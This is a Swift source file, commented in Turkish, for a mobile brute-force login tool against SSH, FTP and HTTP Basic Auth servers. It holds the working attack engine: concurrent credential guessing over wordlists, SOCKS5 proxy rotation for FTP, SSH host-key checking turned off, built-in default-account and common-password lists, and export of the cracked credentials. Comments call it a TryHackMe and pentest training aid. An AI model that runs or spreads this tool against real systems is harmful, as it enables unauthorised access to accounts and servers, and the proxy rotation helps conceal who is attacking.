// Sources/BruteCekirdek.swift
import Foundation
import Network
import Citadel
import Combine

enum BruteProtokol: String, CaseIterable, Identifiable {
    case ssh = "SSH"
    case ftp = "FTP"
    case httpBasic = "HTTP"
    var id: String { rawValue }
    var varsayilanPort: Int {
        switch self {
        case .ssh: return 22
        case .ftp: return 21
        case .httpBasic: return 80
        }
    }
}

enum BruteSonucTuru {
    case basarili, hatali, hata, zamanAsimi
}

enum BruteSoketHata: Error {
    case baglanamadi, proxyReddetti, zamanAsimi, bosYanit, cokBuyukYanit
}

struct BruteLogSatiri: Identifiable {
    let id = UUID()
    let kullanici: String
    let sifre: String
    let proxy: String?
    let tur: BruteSonucTuru
    let detay: String
}

@MainActor
final class BruteMotor: ObservableObject {
    @Published var calisiyor = false
    @Published var loglar: [BruteLogSatiri] = []
    @Published var bulunanlar: [String] = []
    @Published var denenen = 0
    @Published var toplam = 0
    @Published var durum = "Hazır"
    @Published var uyari: String? = nil

    private var durdurmaIstegi = false
    private let maksDeneme = 20_000
    private let proxyMaksBasarisiz = 3
    private var proxyBasarisizSayisi: [String: Int] = [:]
    private var oluProxyler: Set<String> = []

    func durdur() {
        durdurmaIstegi = true
        durum = "Durduruluyor…"
    }

    private func hizAyari(_ seviye: Int) -> (esZamanli: Int, gecikmeMs: Int, zamanAsimiSn: Double) {
        switch seviye {
        case 1: return (1, 1200, 10)
        case 2: return (2, 700, 8)
        case 3: return (3, 300, 6)
        case 4: return (5, 100, 5)
        default: return (8, 0, 4)
        }
    }

    private func sirasizTekillestir(_ liste: [String]) -> [String] {
        var gorulen = Set<String>()
        var sonuc: [String] = []
        for e in liste where !gorulen.contains(e) {
            gorulen.insert(e)
            sonuc.append(e)
        }
        return sonuc
    }

    func baslat(
        protokol: BruteProtokol,
        hedefIP: String,
        port: Int,
        kullanicilar girdiKullanicilar: [String],
        sifreler girdiSifreler: [String],
        proxyListesi girdiProxyListesi: [String],
        proxyKullan: Bool,
        hiz: Int,
        ilkBasarilidaDur: Bool
    ) async {
        guard !calisiyor else { return }
        calisiyor = true
        durdurmaIstegi = false
        loglar = []
        bulunanlar = []
        denenen = 0
        uyari = nil
        proxyBasarisizSayisi = [:]
        oluProxyler = []

        let kullanicilar = sirasizTekillestir(girdiKullanicilar)
        let sifreler = sirasizTekillestir(girdiSifreler)
        let proxyListesi = sirasizTekillestir(girdiProxyListesi)

        var denemeler: [(String, String)] = kullanicilar.flatMap { k in sifreler.map { (k, $0) } }
        if denemeler.count > maksDeneme {
            uyari = "Liste çok büyük (\(denemeler.count) kombinasyon), ilk \(maksDeneme) ile sınırlandı."
            denemeler = Array(denemeler.prefix(maksDeneme))
        }
        toplam = denemeler.count
        durum = "Çalışıyor…"

        let ayar = hizAyari(hiz)
        var proxyIndex = 0

        await withTaskGroup(of: Void.self) { grup in
            var aktif = 0
            var sira = 0
            while sira < denemeler.count {
                if durdurmaIstegi { break }
                if aktif >= ayar.esZamanli {
                    _ = await grup.next()
                    aktif -= 1
                    continue
                }
                let (kullanici, sifre) = denemeler[sira]
                sira += 1

                var proxy: String? = nil
                var atlaGuvenlikIcin = false
                if proxyKullan && protokol == .ftp {
                    if proxyListesi.isEmpty {
                        atlaGuvenlikIcin = true
                    } else {
                        let canliProxyler = proxyListesi.filter { !self.oluProxyler.contains($0) }
                        if canliProxyler.isEmpty {
                            atlaGuvenlikIcin = true
                        } else {
                            proxy = canliProxyler[proxyIndex % canliProxyler.count]
                            proxyIndex += 1
                        }
                    }
                }

                aktif += 1
                grup.addTask { [weak self] in
                    guard let self else { return }
                    if atlaGuvenlikIcin {
                        await self.sonucuIsle(
                            kullanici: kullanici, sifre: sifre,
                            sonuc: (.hata, "Proxy zorunlu ama kullanılabilir proxy yok — güvenlik için direkt bağlanılmadı, atlandı"),
                            proxy: nil, ilkBasarilidaDur: false
                        )
                        return
                    }
                    if ayar.gecikmeMs > 0 {
                        try? await Task.sleep(nanoseconds: UInt64(ayar.gecikmeMs) * 1_000_000)
                    }
                    let sonuc = await self.tekDeneme(
                        protokol: protokol, hedefIP: hedefIP, port: port,
                        kullanici: kullanici, sifre: sifre, proxy: proxy,
                        zamanAsimiSn: ayar.zamanAsimiSn
                    )
                    await self.sonucuIsle(kullanici: kullanici, sifre: sifre, sonuc: sonuc, proxy: proxy, ilkBasarilidaDur: ilkBasarilidaDur)
                }
            }
            for await _ in grup {}
        }

        calisiyor = false
        durum = durdurmaIstegi ? "Durduruldu (\(denenen)/\(toplam))" : "Tamamlandı (\(denenen)/\(toplam))"
    }

    private func sonucuIsle(kullanici: String, sifre: String, sonuc: (BruteSonucTuru, String), proxy: String?, ilkBasarilidaDur: Bool) {
        denenen += 1
        loglar.append(BruteLogSatiri(kullanici: kullanici, sifre: sifre, proxy: proxy, tur: sonuc.0, detay: sonuc.1))
        if loglar.count > 500 { loglar.removeFirst(loglar.count - 500) }

        if let proxy = proxy {
            if sonuc.0 == .hata || sonuc.0 == .zamanAsimi {
                let yeni = (proxyBasarisizSayisi[proxy] ?? 0) + 1
                proxyBasarisizSayisi[proxy] = yeni
                if yeni >= proxyMaksBasarisiz { oluProxyler.insert(proxy) }
            } else {
                proxyBasarisizSayisi[proxy] = 0
            }
        }

        if sonuc.0 == .basarili {
            let kayit = "\(kullanici):\(sifre)"
            if !bulunanlar.contains(kayit) { bulunanlar.append(kayit) }
            Haptics.success()
            if ilkBasarilidaDur { durdurmaIstegi = true }
        }
    }

    private func zamanAsimliCalistir(_ saniye: Double, _ islem: @escaping () async -> (BruteSonucTuru, String)) async -> (BruteSonucTuru, String) {
        await withTaskGroup(of: (BruteSonucTuru, String).self) { grup in
            grup.addTask { await islem() }
            grup.addTask {
                try? await Task.sleep(nanoseconds: UInt64(saniye * 1_000_000_000))
                return (.zamanAsimi, "Zaman aşımı (\(Int(saniye))sn)")
            }
            let sonuc = await grup.next()!
            grup.cancelAll()
            return sonuc
        }
    }

    /// Geçici hatalarda (zaman aşımı / ağ hatası) bir kez daha dener; yanlış şifre gibi kesin sonuçları tekrarlamaz.
    private func tekDeneme(protokol: BruteProtokol, hedefIP: String, port: Int, kullanici: String, sifre: String, proxy: String?, zamanAsimiSn: Double) async -> (BruteSonucTuru, String) {
        func denemeYap() async -> (BruteSonucTuru, String) {
            await zamanAsimliCalistir(zamanAsimiSn) { [weak self] in
                guard let self else { return (.hata, "iptal edildi") }
                switch protokol {
                case .ssh: return await self.sshDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre)
                case .ftp: return await self.ftpDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre, proxy: proxy)
                case .httpBasic: return await self.httpBasicDene(hedefIP: hedefIP, port: port, kullanici: kullanici, sifre: sifre)
                }
            }
        }
        let ilk = await denemeYap()
        if ilk.0 == .hata || ilk.0 == .zamanAsimi {
            return await denemeYap()
        }
        return ilk
    }

    private func hataMesaji(_ error: Error) -> String {
        if let e = error as? BruteSoketHata {
            switch e {
            case .baglanamadi: return "Bağlantı kurulamadı"
            case .proxyReddetti: return "Proxy isteği reddetti"
            case .zamanAsimi: return "Zaman aşımı"
            case .bosYanit: return "Sunucu beklenmedik şekilde bağlantıyı kapattı"
            case .cokBuyukYanit: return "Sunucu çok büyük/anlamsız yanıt gönderdi"
            }
        }
        if let e = error as? NWError {
            switch e {
            case .posix(let kod):
                if kod == .ECONNREFUSED { return "Bağlantı reddedildi (port kapalı olabilir)" }
                if kod == .ETIMEDOUT { return "Zaman aşımı" }
                if kod == .ECONNRESET { return "Bağlantı sıfırlandı" }
                return "Ağ hatası (\(kod))"
            default: return "Ağ hatası: \(e)"
            }
        }
        return "\(error)"
    }

    private func sshDene(hedefIP: String, port: Int, kullanici: String, sifre: String) async -> (BruteSonucTuru, String) {
        do {
            let client = try await SSHClient.connect(
                host: hedefIP,
                port: port,
                authenticationMethod: .passwordBased(username: kullanici, password: sifre),
                hostKeyValidator: .acceptAnything(),
                reconnect: .never
            )
            try? await client.close()
            return (.basarili, "SSH girişi başarılı")
        } catch {
            let msg = "\(error)".lowercased()
            if msg.contains("auth") { return (.hatali, "Yanlış kullanıcı/şifre") }
            return (.hata, hataMesaji(error))
        }
    }

    private func ftpDene(hedefIP: String, port: Int, kullanici: String, sifre: String, proxy: String?) async -> (BruteSonucTuru, String) {
        do {
            let baglanti = try await BruteSoket.ac(hedefIP: hedefIP, port: port, proxy: proxy)
            defer { baglanti.cancel() }
            _ = try await baglanti.yanitOku()
            try await baglanti.yaz("USER \(kullanici)")
            let r1 = try await baglanti.yanitOku()
            if r1.hasPrefix("5") { return (.hatali, "USER reddedildi: \(r1)") }
            try await baglanti.yaz("PASS \(sifre)")
            let r2 = try await baglanti.yanitOku()
            if r2.hasPrefix("230") {
                return (.basarili, "FTP girişi başarılı")
            } else {
                return (.hatali, "Yanlış şifre: \(r2)")
            }
        } catch {
            return (.hata, hataMesaji(error))
        }
    }
}

final class BruteSoket {
    private let baglanti: NWConnection
    private init(_ c: NWConnection) { baglanti = c }

    static func ac(hedefIP: String, port: Int, proxy: String?) async throws -> BruteSoket {
        if let proxy = proxy, let (pIP, pPort) = ayristir(proxy) {
            let c = try await tcpBaglan(ip: pIP, port: pPort)
            try await socks5BaglantiKur(c, hedefIP: hedefIP, hedefPort: port)
            return BruteSoket(c)
        } else {
            let c = try await tcpBaglan(ip: hedefIP, port: port)
            return BruteSoket(c)
        }
    }

    private static func ayristir(_ s: String) -> (String, Int)? {
        let p = s.split(separator: ":")
        guard p.count == 2, let port = Int(p[1]) else { return nil }
        return (String(p[0]), port)
    }

    private static func ipv4Bayt(_ s: String) -> [UInt8]? {
        let parcalar = s.split(separator: ".")
        guard parcalar.count == 4 else { return nil }
        var sonuc: [UInt8] = []
        for p in parcalar {
            guard let deger = UInt8(p) else { return nil }
            sonuc.append(deger)
        }
        return sonuc
    }

    /// Bağlantı kurma/zaman-aşımı yarışını kilitle korur; aynı continuation'ın iki kez tetiklenip çökmesini önler.
    private static func tcpBaglan(ip: String, port: Int) async throws -> NWConnection {
        guard let nwPort = NWEndpoint.Port(rawValue: UInt16(port)) else {
            throw BruteSoketHata.baglanamadi
        }
        return try await withCheckedThrowingContinuation { (cont: CheckedContinuation<NWConnection, Error>) in
            let kilit = NSLock()
            var devam = false
            let c = NWConnection(host: NWEndpoint.Host(ip), port: nwPort, using: .tcp)
            func tekSeferBitir(_ islem: () -> Void) {
                kilit.lock()
                let zatenBitti = devam
                if !zatenBitti { devam = true }
                kilit.unlock()
                if !zatenBitti { islem() }
            }
            c.stateUpdateHandler = { durum in
                switch durum {
                case .ready: tekSeferBitir { cont.resume(returning: c) }
                case .failed(let e): tekSeferBitir { cont.resume(throwing: e) }
                case .cancelled: tekSeferBitir { cont.resume(throwing: BruteSoketHata.baglanamadi) }
                default: break
                }
            }
            c.start(queue: .global())
            DispatchQueue.global().asyncAfter(deadline: .now() + 6) {
                tekSeferBitir { c.cancel(); cont.resume(throwing: BruteSoketHata.zamanAsimi) }
            }
        }
    }

    private static func socks5BaglantiKur(_ c: NWConnection, hedefIP: String, hedefPort: Int) async throws {
        try await yazStatik(c, Data([0x05, 0x01, 0x00]))
        let secim = try await okuTamSayida(c, 2)
        guard secim.count == 2, secim[0] == 0x05, secim[1] == 0x00 else { throw BruteSoketHata.proxyReddetti }

        var istek = Data([0x05, 0x01, 0x00])
        if let ipv4 = ipv4Bayt(hedefIP) {
            istek.append(0x01)
            istek.append(contentsOf: ipv4)
        } else {
            istek.append(0x03)
            let adresVerisi = Array(hedefIP.utf8)
            istek.append(UInt8(adresVerisi.count))
            istek.append(contentsOf: adresVerisi)
        }
        istek.append(UInt8((hedefPort >> 8) & 0xFF))
        istek.append(UInt8(hedefPort & 0xFF))
        try await yazStatik(c, istek)

        let yanit = try await okuTamSayida(c, 4)
        guard yanit.count == 4, yanit[1] == 0x00 else { throw BruteSoketHata.proxyReddetti }
        switch yanit[3] {
        case 0x01: _ = try await okuTamSayida(c, 4 + 2)
        case 0x03:
            let uzunluk = try await okuTamSayida(c, 1)
            _ = try await okuTamSayida(c, Int(uzunluk[0]) + 2)
        case 0x04: _ = try await okuTamSayida(c, 16 + 2)
        default: break
        }
    }

    private static func yazStatik(_ c: NWConnection, _ veri: Data) async throws {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Void, Error>) in
            c.send(content: veri, completion: .contentProcessed { hata in
                if let hata = hata { cont.resume(throwing: hata) } else { cont.resume() }
            })
        }
    }

    private static func okuTamSayida(_ c: NWConnection, _ adet: Int) async throws -> Data {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Data, Error>) in
            c.receive(minimumIncompleteLength: adet, maximumLength: adet) { veri, _, _, hata in
                if let hata = hata { cont.resume(throwing: hata); return }
                guard let veri = veri, veri.count == adet else { cont.resume(throwing: BruteSoketHata.bosYanit); return }
                cont.resume(returning: veri)
            }
        }
    }

    private static func okuParca(_ c: NWConnection) async throws -> Data {
        try await withCheckedThrowingContinuation { (cont: CheckedContinuation<Data, Error>) in
            c.receive(minimumIncompleteLength: 1, maximumLength: 4096) { veri, _, _, hata in
                if let hata = hata { cont.resume(throwing: hata); return }
                guard let veri = veri, !veri.isEmpty else { cont.resume(throwing: BruteSoketHata.bosYanit); return }
                cont.resume(returning: veri)
            }
        }
    }

    func yaz(_ s: String) async throws {
        try await BruteSoket.yazStatik(baglanti, (s + "\r\n").data(using: .utf8)!)
    }

    func yanitOku() async throws -> String {
        var arabellek = Data()
        let maksBoyut = 64 * 1024
        while true {
            arabellek.append(try await BruteSoket.okuParca(baglanti))
            if arabellek.count > maksBoyut { throw BruteSoketHata.cokBuyukYanit }
            guard let metin = String(data: arabellek, encoding: .utf8) else { continue }
            let satirlar = metin.components(separatedBy: "\r\n").filter { !$0.isEmpty }
            if let son = satirlar.last, son.count >= 4 {
                let kod = son.prefix(3)
                let ayiraç = son[son.index(son.startIndex, offsetBy: 3)]
                if ayiraç == " " && kod.allSatisfy({ $0.isNumber }) {
                    return son
                }
            }
        }
    }

    func cancel() { baglanti.cancel() }
}

// MARK: ════════════════════════════════════════════════════════════════
// MARK: - EKLENTİ BÖLÜMÜ (aşağısı tamamen yeni kod — yukarıdaki motor mantığına dokunulmadı)
// MARK: ════════════════════════════════════════════════════════════════

// MARK: - Dahili mini wordlist'ler
/// Hızlı Başlat modunda tek tıkla doldurmak için küçük, yaygın kombinasyon listeleri.
/// Gerçek bir pentest'te rockyou.txt gibi büyük listeler kullanılır; burada sadece
/// hızlı deneme/eğitim amaçlı küçük bir çekirdek set tutuyoruz.
enum BruteWordlist {
    static let yaygınKullanicilar: [String] = [
        "root", "admin", "administrator", "user", "test", "guest",
        "ubuntu", "pi", "oracle", "postgres", "ftp", "www", "web",
        "service", "support", "backup", "demo", "operator", "deploy"
    ]

    static let yaygınSifreler: [String] = [
        "123456", "password", "admin", "root", "toor", "12345678",
        "qwerty", "letmein", "welcome", "changeme", "password123",
        "admin123", "test123", "12345", "1234", "1234567890",
        "iloveyou", "abc123", "000000", "trustno1", "guest", "ftp"
    ]

    /// Protokole göre öne çıkan varsayılan kombinasyonlar (SSH/FTP sunucularında
    /// gerçekten sık rastlanan birkaç klasik varsayılan hesap).
    static func protokoleOzelCiftler(_ p: BruteProtokol) -> [(String, String)] {
        switch p {
        case .ssh:
            return [("root", "toor"), ("root", "root"), ("admin", "admin"), ("pi", "raspberry")]
        case .ftp:
            return [("anonymous", ""), ("ftp", "ftp"), ("admin", "admin")]
        case .httpBasic:
            return [("admin", "admin"), ("admin", "password")]
        }
    }
}

// MARK: - Dosyadan / metinden liste okuma
/// Kullanıcı bir .txt wordlist dosyası seçtiğinde ya da "kullanici:sifre" formatlı
/// birleşik bir liste yapıştırdığında ayrıştırmak için kullanılır.
enum BruteDosyaOkuyucu {
    /// Bir metin dosyasını satır satır okuyup boş satırları ve "#" ile başlayan
    /// yorum satırlarını eler.
    static func satirlariOku(url: URL) -> [String] {
        let erisimAlindi = url.startAccessingSecurityScopedResource()
        defer { if erisimAlindi { url.stopAccessingSecurityScopedResource() } }
        guard let veri = try? Data(contentsOf: url),
              let metin = String(data: veri, encoding: .utf8) ?? String(data: veri, encoding: .isoLatin1) else {
            return []
        }
        return satirlariAyikla(metin)
    }

    static func satirlariAyikla(_ metin: String) -> [String] {
        metin
            .split(whereSeparator: { $0 == "\n" || $0 == "\r\n" || $0 == "\r" })
            .map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }
            .filter { !$0.isEmpty && !$0.hasPrefix("#") }
    }

    /// "kullanici:sifre" formatlı (rockyou/combo-list tarzı) satırları ayrıştırır.
    /// Örn: "admin:123456" -> ("admin", "123456")
    static func eslesmisCiftleriAyristir(_ satirlar: [String]) -> [(String, String)] {
        satirlar.compactMap { satir -> (String, String)? in
            guard let ayracIndex = satir.firstIndex(of: ":") else { return nil }
            let kullanici = String(satir[satir.startIndex..<ayracIndex])
            let sifre = String(satir[satir.index(after: ayracIndex)...])
            guard !kullanici.isEmpty else { return nil }
            return (kullanici, sifre)
        }
    }

    /// Bir metnin "kullanici:sifre" formatlı birleşik liste mi yoksa düz liste mi
    /// olduğunu kaba bir sezgiyle tahmin eder (satırların çoğunda ":" varsa birleşik kabul eder).
    static func birlesikListeMi(_ satirlar: [String]) -> Bool {
        guard !satirlar.isEmpty else { return false }
        let ikiNoktaliSayisi = satirlar.filter { $0.contains(":") }.count
        return Double(ikiNoktaliSayisi) / Double(satirlar.count) > 0.6
    }
}

// MARK: - HTTP Basic Auth desteği
/// TryHackMe odalarında SSH/FTP kadar sık karşılaşılan bir senaryo: web arayüzünde
/// HTTP Basic Auth korumalı bir sayfa/panel. Mevcut SSH/FTP motoruna paralel,
/// aynı akışa (tekDeneme → zamanAsimliCalistir → sonucuIsle) bağlanan ayrı bir deneme fonksiyonu.
extension BruteMotor {
    func httpBasicDene(hedefIP: String, port: Int, kullanici: String, sifre: String) async -> (BruteSonucTuru, String) {
        let semaIceriyorMu = hedefIP.lowercased().hasPrefix("http://") || hedefIP.lowercased().hasPrefix("https://")
        let temelAdres = semaIceriyorMu ? hedefIP : "http://\(hedefIP):\(port)"
        guard let url = URL(string: temelAdres) else {
            return (.hata, "Geçersiz hedef adres")
        }

        var istek = URLRequest(url: url)
        istek.timeoutInterval = 6
        istek.httpMethod = "GET"
        let kimlikMetni = "\(kullanici):\(sifre)"
        guard let kimlikVerisi = kimlikMetni.data(using: .utf8) else {
            return (.hata, "Kimlik bilgisi kodlanamadı")
        }
        istek.setValue("Basic \(kimlikVerisi.base64EncodedString())", forHTTPHeaderField: "Authorization")

        do {
            let (_, yanit) = try await URLSession.shared.data(for: istek)
            guard let http = yanit as? HTTPURLResponse else {
                return (.hata, "HTTP yanıtı okunamadı")
            }
            switch http.statusCode {
            case 200..<300:
                return (.basarili, "HTTP \(http.statusCode) — giriş kabul edildi")
            case 401, 403:
                return (.hatali, "HTTP \(http.statusCode) — reddedildi")
            default:
                return (.hata, "HTTP \(http.statusCode) — beklenmeyen yanıt")
            }
        } catch {
            return (.hata, "Bağlantı hatası: \(error.localizedDescription)")
        }
    }
}

// MARK: - Sonuçları dışa aktarma
/// Taramadan sonra bulunan hesapları ve tam logu paylaşılabilir metin/CSV haline getirir.
/// Mevcut motor mantığına dokunmaz, sadece @Published alanları (loglar/bulunanlar) okur.
extension BruteMotor {
    func bulunanlariMetneDonustur(hedef: String, protokol: BruteProtokol) -> String {
        var satirlar = [
            "# Brute-force sonuç raporu",
            "# Hedef: \(hedef) — Protokol: \(protokol.rawValue)",
            "# Oluşturulma: \(Stamp.now())",
            "# Toplam deneme: \(denenen)/\(toplam)",
            ""
        ]
        if bulunanlar.isEmpty {
            satirlar.append("Bulunan hesap yok.")
        } else {
            satirlar.append("Bulunan hesaplar:")
            satirlar.append(contentsOf: bulunanlar.map { "  - \($0)" })
        }
        return satirlar.joined(separator: "\n")
    }

    func loguCSVDonustur() -> String {
        var satirlar = ["kullanici,sifre,proxy,sonuc,detay"]
        for l in loglar {
            let proxyMetin = l.proxy ?? ""
            let turMetin: String
            switch l.tur {
            case .basarili: turMetin = "basarili"
            case .hatali: turMetin = "hatali"
            case .hata: turMetin = "hata"
            case .zamanAsimi: turMetin = "zaman_asimi"
            }
            let guvenliDetay = l.detay
                .replacingOccurrences(of: ",", with: ";")
                .replacingOccurrences(of: "\n", with: " ")
            satirlar.append("\(l.kullanici),\(l.sifre),\(proxyMetin),\(turMetin),\(guvenliDetay)")
        }
        return satirlar.joined(separator: "\n")
    }

    /// Verilen metni geçici bir dosyaya yazar ve paylaşım/kaydetme için URL döner (ShareButton ile kullanılır).
    func metniGeciciDosyayaYaz(_ icerik: String, dosyaAdi: String) -> URL? {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent(dosyaAdi)
        do {
            try icerik.write(to: url, atomically: true, encoding: .utf8)
            return url
        } catch {
            return nil
        }
    }

    /// "Kaldığı yerden devam et": durdurulan bir taramada hangi kombinasyonların
    /// henüz denenmediğini, orijinal kullanıcı/şifre listelerinden hesaplar.
    /// Motorun iç akışına dokunmaz; View bu listeyi alıp yeni bir `baslat` çağrısı yapar.
    func kalanKombinasyonlar(kullanicilar: [String], sifreler: [String]) -> (kullanicilar: [String], sifreler: [String]) {
        guard denenen > 0, denenen < toplam else { return (kullanicilar, sifreler) }
        let denenmisKullanicilar = Set(loglar.map { $0.kullanici })
        // Basit ve güvenli yaklaşım: tamamen denenmiş kullanıcı adlarını listeden çıkar,
        // şifre listesini olduğu gibi bırak (kullanıcı×şifre çarpımı yeniden kurulur).
        let kalanKullanicilar = kullanicilar.filter { !denenmisKullanicilar.contains($0) || !tamamenDenendiMi($0, sifreler: sifreler) }
        return (kalanKullanicilar.isEmpty ? kullanicilar : kalanKullanicilar, sifreler)
    }

    private func tamamenDenendiMi(_ kullanici: String, sifreler: [String]) -> Bool {
        let buKullanicininDenemeleri = Set(loglar.filter { $0.kullanici == kullanici }.map { $0.sifre })
        return Set(sifreler).isSubset(of: buKullanicininDenemeleri)
    }
}

// MARK: - Olası IP engellenmesi / rate-limit izleyicisi
/// BruteMotor'a hiç dokunmadan, Combine ile `loglar` akışını dışarıdan izler.
/// Ardışık hata/zaman-aşımı oranı yükselirse kullanıcıyı uyarır — proxy ile atlatmak
/// yerine hızı düşürüp/durdurmayı önerir (savunma amaçlı, atlatma amaçlı değil).
@MainActor
final class BruteIzleyici: ObservableObject {
    @Published private(set) var sonUyari: String? = nil
    @Published private(set) var saniyedeDeneme: Double = 0
    @Published private(set) var engellenmeSeviyesi: Int = 0 // 0 normal, 1 dikkat, 2 kritik

    private var iptal: AnyCancellable?
    private var sonDenenenSayisi = 0
    private var sonOlcumZamani = Date()

    func izlemeyeBasla(_ motor: BruteMotor) {
        sıfirla()
        iptal = motor.$loglar
            .receive(on: DispatchQueue.main)
            .sink { [weak self] loglar in
                self?.analizEt(loglar)
            }
    }

    func izlemeyiDurdur() {
        iptal?.cancel()
        iptal = nil
        sıfirla()
    }

    private func sıfirla() {
        sonUyari = nil
        saniyedeDeneme = 0
        engellenmeSeviyesi = 0
        sonDenenenSayisi = 0
        sonOlcumZamani = Date()
    }

    private func analizEt(_ loglar: [BruteLogSatiri]) {
        let simdi = Date()
        let gecenSure = simdi.timeIntervalSince(sonOlcumZamani)
        if gecenSure > 0.4 {
            let delta = max(0, loglar.count - sonDenenenSayisi)
            saniyedeDeneme = Double(delta) / gecenSure
            sonDenenenSayisi = loglar.count
            sonOlcumZamani = simdi
        }

        let pencere = loglar.suffix(15)
        guard pencere.count >= 8 else { return }
        let hataSayisi = pencere.filter { $0.tur == .hata || $0.tur == .zamanAsimi }.count
        let oran = Double(hataSayisi) / Double(pencere.count)

        if oran >= 0.7 {
            engellenmeSeviyesi = 2
            sonUyari = "Son denemelerin çoğu hata/zaman aşımı veriyor — hedef muhtemelen seni engellemeye başladı. Durdurup biraz bekle veya hızı düşür."
        } else if oran >= 0.4 {
            engellenmeSeviyesi = 1
            sonUyari = "Hata oranı artıyor. Bir kademe yavaşlatmanı öneririm."
        } else {
            engellenmeSeviyesi = 0
            sonUyari = nil
        }
    }
}
